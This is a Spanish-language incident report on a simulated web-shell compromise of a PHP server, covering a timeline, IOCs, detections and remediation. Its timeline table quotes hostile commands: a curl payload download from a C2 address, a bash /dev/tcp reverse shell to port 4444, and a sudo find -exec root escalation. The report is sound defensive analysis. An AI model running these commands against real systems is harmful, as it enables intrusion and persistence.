# INC-001: web shell y escalamiento a root en web01

> Incidente simulado con datos sintéticos (ver el [README](../README.md)). Las IP son de rangos de documentación y se muestran con los puntos entre corchetes.

| Campo | Valor |
|---|---|
| ID | INC-001 |
| Estado | Informe final (simulación) |
| Severidad | Crítica |
| Veredicto | **Verdadero positivo**, confianza alta |
| Host | `web01` (portal PHP: nginx + PHP-FPM) |
| Fecha del incidente | 2026-11-18, de 02:14:07 a 02:20:01 UTC (5 min 54 s observados) |
| Detección | Cinco reglas Sigma del repositorio; primera alerta a las 02:14:07 UTC (ATK-002, `webshell_script_in_uploads`) |
| Analista | Nicolás Ormeño |
| Fecha del informe | 2026-12-12 |

## Resumen

Un POST a `/portal/upload.php` desde `203[.]0[.]113[.]66` fue seguido, 43 ms después, por la creación de `uploads/avatar_8f3a.php` por parte de `php-fpm`. Ese archivo se usó como web shell: reconocimiento del sistema, descarga de un payload desde `198[.]51[.]100[.]23`, reverse shell al puerto 4444, escalamiento a root con `sudo find -exec` y una tarea en `/etc/cron.d/` que ejecuta el payload como root. La telemetría termina con el payload corriendo como root.

## Veredicto

**Verdadero positivo.** Las razones:

1. Las reglas alertaron en 8 de los 10 eventos: la creación del web shell (ATK-002), cuatro shells lanzadas por `php-fpm` desde `uploads/` (ATK-003 a ATK-006), el `sudo` de `www-data` (ATK-008), la tarea creada en `/etc/cron.d/` (ATK-009) y el binario oculto ejecutado desde `/tmp` (ATK-010).
2. El mismo proceso `php-fpm` (PID 1187) escribió un `.php` en `uploads/` unos 34 segundos antes de la primera shell.
3. La IP `198[.]51[.]100[.]23` y el hash del payload figuran como maliciosos en la intel local, y la IP de origen del POST figura como sospechosa.
4. Después de la primera alerta aparece actividad como `root` y se crea persistencia.

**Frente a los falsos positivos más parecidos.** BEN-021 (`df -h /var/www; uname -r`) también es una shell lanzada por `php-fpm`. Corre desde `public/`, sin ningún `.php` nuevo ni IP externa antes, y sin nada sospechoso después. ATK-003 corre desde `uploads/`, con un `.php` recién escrito, un POST de una IP con `python-requests` y, después, `sudo`, `curl` y una reverse shell. BEN-023 (`sudo systemctl reload php8.1-fpm`) es un `sudo` de `www-data`, igual que ATK-008, pero lo lanza `php artisan schedule:run` desde `/var/www/portal` con un comando exacto, sin `find` ni shell. BEN-024 (`.mount_nvim.../nvim`) corre desde una carpeta oculta de `/tmp`, como ATK-010, pero lo abre `mrojas` desde su `bash` de login y no hay una tarea de cron detrás.

## Línea de tiempo (UTC, 2026-11-18)

| Hora | ID | Usuario | Qué ocurre | ATT&CK | Alerta (regla) |
|---|---|---|---|---|---|
| 02:14:07 | ATK-001 | - | POST a `/portal/upload.php` desde `203[.]0[.]113[.]66` (`python-requests/2.32.3`, respuesta 200) | T1190 | |
| 02:14:07 | ATK-002 | www-data | `php-fpm` escribe `/var/www/portal/uploads/avatar_8f3a.php` | T1505.003 | `webshell_script_in_uploads` |
| 02:14:41 | ATK-003 | www-data | `sh -c id; uname -a` desde `uploads/` | T1059.004, T1033, T1082 | `webserver_spawns_shell` |
| 02:15:19 | ATK-004 | www-data | `sh -c cat /etc/passwd; sudo -n -l` | T1087.001, T1033, T1069.001 | `webserver_spawns_shell` |
| 02:16:52 | ATK-005 | www-data | `curl` descarga `hxxp://198[.]51[.]100[.]23:8080/u` a `/tmp/.cache-upd` y le da permiso de ejecución | T1105, T1222.002, T1564.001 | `webserver_spawns_shell` |
| 02:17:30 | ATK-006 | www-data | Reverse shell: `bash -i >& /dev/tcp/198[.]51[.]100[.]23/4444` | T1059.004 | `webserver_spawns_shell` |
| 02:17:30 | ATK-007 | www-data | `bash` (PID 24131) abre una conexión a `198[.]51[.]100[.]23:4444` | T1095 | |
| 02:18:44 | ATK-008 | www-data | `sudo -n /usr/bin/find . -maxdepth 0 -exec /bin/sh -p ; -quit` | T1548.003 | `sudo_by_web_account` |
| 02:19:27 | ATK-009 | root | Crea `/etc/cron.d/system-cache-update` | T1053.003, T1036.005 | `cron_unexpected_writer` |
| 02:20:01 | ATK-010 | root | Ejecuta `/tmp/.cache-upd` (SHA256 `e848c927...`) | T1053.003, T1564.001 | `hidden_binary_in_tmp` |

Enlaces por PID: ATK-003 a ATK-006 salen del `php-fpm` que escribió ATK-002. El padre del `sudo` (ATK-008) es el `bash` que abrió la conexión al C2 (ATK-007). La primera alerta (ATK-002) llega 4 min 37 s antes del `sudo`, 5 min 20 s antes de la persistencia y 5 min 54 s antes de que el payload corra como root.

## Indicadores (IOC)

| Tipo | Indicador | Veredicto (intel local) |
|---|---|---|
| IP | `198[.]51[.]100[.]23` | Malicioso: servidor de comando y control y de payloads |
| URL | `hxxp://198[.]51[.]100[.]23:8080/u` | Malicioso, por su host |
| SHA256 | `e848c927b863dd43a2c6d287f6057db1125baa9408ab2f72ba3cbf57668c5e3b` | Malicioso: implante del laboratorio |
| IP | `203[.]0[.]113[.]66` | Sospechoso: escaneo y explotación automatizada |
| Ruta | `/var/www/portal/uploads/avatar_8f3a.php` | Web shell |
| Ruta | `/tmp/.cache-upd` | Payload oculto |
| Ruta | `/etc/cron.d/system-cache-update` | Persistencia |

## Alcance e impacto

El host `web01` quedó comprometido con acceso root. Credenciales y llaves guardadas en él deben considerarse expuestas. La telemetría no permite saber si hubo movimiento lateral o robo de datos, ni qué hizo el atacante dentro de la sesión de root.

## Acciones recomendadas

**Contención**

1. Aislar `web01` de la red sin apagarlo, para conservar memoria y logs.
2. Bloquear `198[.]51[.]100[.]23` y `203[.]0[.]113[.]66` en el firewall.
3. Copiar como evidencia `avatar_8f3a.php`, `/tmp/.cache-upd`, `/etc/cron.d/system-cache-update` y los logs.

**Erradicación y recuperación**

4. Como el atacante tuvo root, reconstruir el servidor desde una imagen limpia en vez de limpiarlo.
5. Rotar las credenciales y llaves que estaban en `web01`, como la clave de la base de datos de la aplicación.
6. Buscar en el resto de la red el hash, el nombre `system-cache-update` y conexiones a las dos IP.

**Causa raíz**

7. Validar los archivos subidos (extensión permitida, tipo real, almacenamiento fuera del directorio web) y bloquear la ejecución de PHP en `uploads/`.
8. Quitar `find` de las reglas `sudo` de `www-data`, evitar `sudo` para cuentas de servicio y revisar `/etc/sudoers.d/`.

Las mejoras de detección pendientes están en el roadmap del [README](../README.md).

## Límites de este informe

- Los datos son sintéticos y la inteligencia es local.
- Ninguna regla evalúa el log web (ATK-001) ni la conexión de red (ATK-007): esos dos pasos no tienen alerta propia.
- Cuatro de las cinco reglas se escribieron después de ver este ataque. Que juntas alerten en los pasos que evalúan no demuestra que detecten un ataque distinto.
- Que el POST causó la creación del archivo se infiere por la diferencia de 43 ms; el log de nginx no guarda el cuerpo de la petición.
- La telemetría no muestra `/etc/sudoers`. Que `www-data` puede ejecutar `find` con `sudo` sin contraseña se infiere de lo que ocurre después del ATK-008 y debe comprobarse en el servidor.
- Faltan los eventos de creación de `bash -i` y de la shell de root, así que no se puede enlazar por PID entre ATK-008 y ATK-009.

## Cómo se generó

La línea de tiempo, la regla que alertó en cada evento, los indicadores y los enlaces por PID salen de `python automation/triage_enricher.py`. El mapeo a ATT&CK, el veredicto final y las acciones recomendadas son del analista.
